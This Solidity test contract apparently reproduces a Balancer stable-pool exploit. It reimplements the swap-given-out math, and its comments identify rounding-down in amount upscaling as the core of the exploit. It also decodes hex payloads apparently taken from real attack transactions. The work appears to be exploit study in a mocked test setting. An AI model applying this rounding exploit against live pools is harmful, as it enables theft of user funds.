// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import { Test, console } from "forge-std/Test.sol";
import "@balancer-labs/v2-solidity-utils/contracts/math/Math.sol";
import "@balancer-labs/v2-solidity-utils/contracts/math/FixedPoint.sol";
import "@balancer-labs/v2-solidity-utils/contracts/helpers/ScalingHelpers.sol";
import "@balancer-labs/v2-interfaces/contracts/vault/IPoolSwapStructs.sol";
// import "@balancer-labs/v2-pool-utils/contracts/BasePool.sol";
// import "@balancer-labs/v2-pool-utils/contracts/BaseGeneralPool.sol";
import "@balancer-labs/pool-stable/contracts/StableMath.sol";
import "@balancer-labs/vault/contracts/UserBalance.sol";
import "@balancer-labs/vault/contracts/AssetTransfersHandler.sol";
import "@balancer-labs/v2-solidity-utils/contracts/openzeppelin/SafeCast.sol";

import "./BalancerAttack.sol";

contract BalancerAttackerTwo is AssetTransfersHandler {
    // using FixedPoint for uint256;
    using Math for uint256;
    using SafeCast for uint256;
    
    // Internal Balance for each token, for each account. <---- UserBalance logic typically in a Vault implemented here for Testing
    mapping(address => mapping(IERC20 => uint256)) private _internalTokenBalance;
    
    constructor(IWETH weth) AssetHelpers(weth) {

    }

    //can't figure out the name but im pretty sure this is the input structure
    //figured it out so this is basically a recreation of the _swapwithPool (but basically_swapGivenOut) but simplified without all the checks and reads. Since we know the direction, type of swap (given out - kind = 1), and values such as amp and fee, this is the "effective" logic (and params) that gets called through the pool swap logic
    //This is even the exact signature of the 'helper' exploit contract function - 0x524c9e20 (except for the assets param that was added for testing)
    function swapGivenOut(
        IAsset[] memory assets,
        uint256[] memory balances,
        uint256[] memory scalingFactors,
        uint256 tokenIn,
        uint256 tokenOut,
        uint256 amountOut,
        uint256 amp,
        uint256 fee
    ) external returns (uint256[] memory) {
        // console.log('----- SWAP GIVEN OUT CALLED -----');
        console.log('TokenIn internalBalance: ',_getInternalBalance(msg.sender, _asIERC20(assets[tokenIn])));
        console.log('TokenOut internalBalance: ',_getInternalBalance(msg.sender, _asIERC20(assets[tokenOut])));
        // console.log('Amount: ', amountOut);
        
        // for (uint i = 0; i < balances.length; i++) {
        //     console.log('Balance', i, ':', balances[i]);
        // }
        
        _upscaleArray(balances, scalingFactors);
        // for (uint i = 0; i < balances.length; i++) {
        //     console.log('Upscaled Balance', i, ':', balances[i]);
        // }        

        // for (uint i = 0; i < scalingFactors.length; i++) {
        //     console.log('Scaling Factor', i, ':', scalingFactors[i]);
        // }

        // console.log('AmountOut: ', amountOut);
        // console.log('sF: ', scalingFactors[tokenOut]);

        uint256 amount = _upscale(amountOut, scalingFactors[tokenOut]); // alright well this is the core of the exploit as this actually rounds down the amount Out which in turns underestimates the required amountIn. For example, first round Exact calc results in 70,875.824329450750840712 but this function returns 70,875 when I suppose it should return 70876.
        // console.log('Upscaled amountOut:', amount);

        uint256 invariant = StableMath._calculateInvariant(amp, balances); // and this as well I suppose. (I think) This is the reason for the specific trickAmount of like 17, as I think lower (small) numbers will have precision loss w/ newtons method - this might be a misunderstnading of the trickAmt tho we'll see
        // console.log('Invariant: ', invariant);

        uint256 amountIn = StableMath._calcInGivenOut( // This is the core math of the swap that eventually gets called after all the checks and reads and logic and whatever in the pool logic
            amp,
            balances,
            tokenIn,
            tokenOut,
            amount,
            invariant
        );
        // console.log('AmountIn: ', amountIn);

        amountIn = _downscaleUp(amountIn, scalingFactors[tokenIn]);
        // console.log('Downscaled AmountIn: ', amountIn);

        amountIn = _addSwapFeeAmount(amountIn, fee);
        // console.log('AmountIn with Fee: ', amountIn);

        _downscaleUpArray(balances, scalingFactors); // return it to the original balances (this is not in the actual Balancer _swapGivenOut function, but is needed for the exploit logic)

        balances[tokenIn] += amountIn; // "Vault" Balances
        balances[tokenOut] -= amountOut; // "Vault" Balances

        // console.log('test 1');

        _receiveAsset(assets[tokenIn], amountIn, payable(msg.sender), true); // for testing mock internal balance
        // // console.log('test 2');
        _sendAsset(assets[tokenOut], amountOut, payable(msg.sender), true);
        // console.log('test 3');
        console.log('-----  Balances Updated -----');
        console.log('TokenIn internalBalance: ',_getInternalBalance(msg.sender, _asIERC20(assets[tokenIn])));
        console.log('TokenOut internalBalance: ',_getInternalBalance(msg.sender, _asIERC20(assets[tokenOut])));
        
        for (uint i = 0; i < balances.length; i++) {
            console.log('New Balance:', i, ':', balances[i]);
        }
        bytes memory payload = hex'00000000000000000000000000000000000000000000000000000000000000e00000000000000000000000000000000000000000000000000000000000000140000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000dec0000000000000000000000000000000000000000000000000000000000030d4000000000000000000000000000000000000000000000000000005af3107a400000000000000000000000000000000000000000000000000000000000000000020000000000000000000000000000000000000000000000000000000000001165000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000020000000000000000000000000000000000000000000000000de0b6b3a76400000000000000000000000000000000000000000000000000000eaf3dcf759a56ac';
       
        uint256[] memory heads = decodeRaw(payload);
        for (uint i = 0; i < heads.length; i++) {
            console.log('Head', i, ':', heads[i]);
        }
            uint256[] memory arr = readArray(payload, 224);
            // console.log('  Array length at head', i, ':', arr.length);
            for (uint j = 0; j < arr.length; j++) {
                console.log('    Element', j, ':', arr[j]);
            }

        return balances;

    }

    //Same function as in Balancer but instead of reading the pool's memory we just pass the fee directly
    function _addSwapFeeAmount(uint256 amount, uint256 fee) internal view returns (uint256) {
        // This returns amount + fee amount, so we round up (favoring a higher fee amount).
        // return amount.divUp(fee.complement());
        return FixedPoint.divUp(amount, FixedPoint.complement(fee));
    }

    // function _swapGivenOut(
    //     SwapRequest memory swapRequest,
    //     uint256[] memory balances,
    //     uint256 indexIn,
    //     uint256 indexOut,
    //     uint256[] memory scalingFactors
    // ) internal virtual returns (uint256) {
    //     _upscaleArray(balances, scalingFactors);
    //     swapRequest.amount = _upscale(swapRequest.amount, scalingFactors[indexOut]);

    //     uint256 amountIn = _onSwapGivenOut(swapRequest, balances, indexIn, indexOut);

    //     // amountIn tokens are entering the Pool, so we round up.
    //     amountIn = _downscaleUp(amountIn, scalingFactors[indexIn]);

    //     // Fees are added after scaling happens, to reduce the complexity of the rounding direction analysis.
    //     return _addSwapFeeAmount(amountIn);
    // }




    function testing(
        uint256[] memory balances,
        uint256[] memory scalingFactors,
        uint256 tokenIn,
        uint256 tokenOut,
        uint256 amountOut,
        uint256 amp,
        uint256 fee
    ) external returns (uint256[] memory returnBalances) {
        // console.log('BalancerAttackerTwo calculate called');
        bytes memory test = abi.encode(
            // BalancerAttackerTwo.calculate.selector,
            balances,
            scalingFactors,
            tokenIn,
            tokenOut,
            amountOut,
            amp,
            fee
        );
        console.logBytes(test);

        bytes memory payload = hex'00000000000000000000000000000000000000000000000000000000000000e0000000000000000000000000000000000000000000000000000000000000014000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000174876e7fb00000000000000000000000000000000000000000000000000000000004c4b4000000000000000000000000000000000000000000000000000005af3107a40000000000000000000000000000000000000000000000000000000000000000002000000000000000000000000000000000000000000000000000000174876e800000000000000000000000000000000000000000000000000000000174876e800000000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000010e79e6d03d285780000000000000000000000000000000000000000000000000de0b6b3a7640000';
        //     (uint256[] memory balances, uint256[] memory scalingFactors, uint256 tokenIn, uint256 tokenOut, uint256 amountOut, uint256 amp, uint256 fee) =
        // abi.decode(payload, (uint256[], uint256[], uint256, uint256, uint256, uint256, uint256));

        //     console.log('Decoded successfully');
        //     for (uint i = 0; i < balances.length; i++) {
        //         console.log('Balance', i, ':', balances[i]);
        //     }
        //     for (uint i = 0; i < scalingFactors.length; i++) {
        //         console.log('Scaling Factor', i, ':', scalingFactors[i]);
        //     }
        //     console.log('tokenIn:', tokenIn);
        //     console.log('tokenOut:', tokenOut);
        //     console.log('amountOut:', amountOut);
        //     console.log('amp:', amp);
        //     console.log('fee:', fee);
        uint256[] memory heads = decodeRaw(payload);
        for (uint i = 0; i < heads.length; i++) {
            console.log('Head', i, ':', heads[i]);
        }
            uint256[] memory arr = readArray(payload, 224);
            // console.log('  Array length at head', i, ':', arr.length);
            for (uint j = 0; j < arr.length; j++) {
                console.log('    Element', j, ':', arr[j]);
            }
        //     arr = readArray(payload, 320);
        //     for (uint j = 0; j < arr.length; j++) {
        //         console.log('    Element', j, ':', arr[j]);
        //     }
        // }
    }

    
    //For testing / reading real-Tx data
    function decodeRaw(bytes memory payload) public pure returns (uint256[] memory heads) {
        // Let's read the first 7 words (for your example)
        heads = new uint256[](7);
        assembly {
            let data := add(payload, 32) // skip length
            for { let i := 0 } lt(i, 7) { i := add(i, 1) } {
                mstore(add(heads, add(32, mul(i, 32))), mload(add(data, mul(i, 32))))
            }
        }
    }
     //For testing / reading real-Tx data
    function readArray(bytes memory payload, uint256 offset) public pure returns (uint256[] memory arr) {
        assembly {
            let data := add(payload, 32)
            let arrOffset := add(data, offset)
            let len := mload(arrOffset)
            arr := mload(0x40)
            mstore(arr, len)
            let arrData := add(arr, 32)
            for { let i := 0 } lt(i, len) { i := add(i, 1) } {
                mstore(add(arrData, mul(i, 32)), mload(add(arrOffset, add(32, mul(i, 32)))))
            }
            mstore(0x40, add(arrData, mul(len, 32)))
        }
    }


    /** --------------------------------------------
     * @dev the below are functions from UserBalance.sol to manage internal balances for testing. Inheriting the whole thing was a headache
     -------------------------------------------- */
    

    /**
     * @dev Increases `account`'s Internal Balance for `token` by `amount`.
     */
    function _increaseInternalBalance(
        address account,
        IERC20 token,
        uint256 amount
    ) internal override {
        uint256 currentBalance = _getInternalBalance(account, token);
        uint256 newBalance = currentBalance.add(amount);
        _setInternalBalance(account, token, newBalance, amount.toInt256());
    }

    /**
     * @dev Decreases `account`'s Internal Balance for `token` by `amount`. If `allowPartial` is true, this function
     * doesn't revert if `account` doesn't have enough balance, and sets it to zero and returns the deducted amount
     * instead.
     */
    function _decreaseInternalBalance(
        address account,
        IERC20 token,
        uint256 amount,
        bool allowPartial
    ) internal override returns (uint256 deducted) {
        uint256 currentBalance = _getInternalBalance(account, token);
        // console.log('Current Internal Balance:', currentBalance);
        _require(allowPartial || (currentBalance >= amount), Errors.INSUFFICIENT_INTERNAL_BALANCE);
        // console.log('test');

        deducted = Math.min(currentBalance, amount);
        // console.log('Deducted Amount:', deducted);
        // By construction, `deducted` is lower or equal to `currentBalance`, so we don't need to use checked
        // arithmetic.
        uint256 newBalance = currentBalance - deducted;
        // console.log('New Internal Balance:', newBalance);
        _setInternalBalance(account, token, newBalance, -(deducted.toInt256()));
    }

    /**
     * @dev Sets `account`'s Internal Balance for `token` to `newBalance`.
     *
     * Emits an `InternalBalanceChanged` event. This event includes `delta`, which is the amount the balance increased
     * (if positive) or decreased (if negative). To avoid reading the current balance in order to compute the delta,
     * this function relies on the caller providing it directly.
     */
    function _setInternalBalance(
        address account,
        IERC20 token,
        uint256 newBalance,
        int256 delta
    ) private {
        // console.log('Delta:', delta);
        _internalTokenBalance[account][token] = newBalance;
        // console.log('Done setting internal balance');
        // emit InternalBalanceChanged(account, token, delta);
    }

    /**
     * @dev Returns `account`'s Internal Balance for `token`.
     */
    function _getInternalBalance(address account, IERC20 token) internal view returns (uint256) {
        return _internalTokenBalance[account][token];
    }

    

}


